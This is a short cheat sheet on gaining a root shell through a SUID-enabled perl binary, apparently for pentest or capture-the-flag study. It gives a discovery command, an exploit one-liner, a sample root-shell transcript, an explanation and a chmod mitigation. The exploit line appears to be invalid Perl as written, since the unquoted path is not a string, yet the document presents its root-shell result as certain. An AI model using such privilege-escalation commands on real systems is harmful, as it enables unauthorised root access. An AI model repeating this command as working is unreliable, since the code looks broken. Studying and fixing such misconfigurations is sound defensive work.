# SUID PrivEsc: perl

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep perl
```

Expected output:

```text
/usr/bin/perl
```

# 2. Exploitation
the exploit/abuse command:

```bash
perl -e "exec /bin/bash -p;"
```
command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ perl -e "exec /bin/bash -p;"         <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: perl -e "exec /bin/bash -p;"

+ perl -e = execute inline code (same role as python's -c).

+ exec replaces the running SUID perl process with /bin/bash, so the new shell inherits euid=0.

+ -p stops bash from dropping privileges back to the real UID.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/perl
```
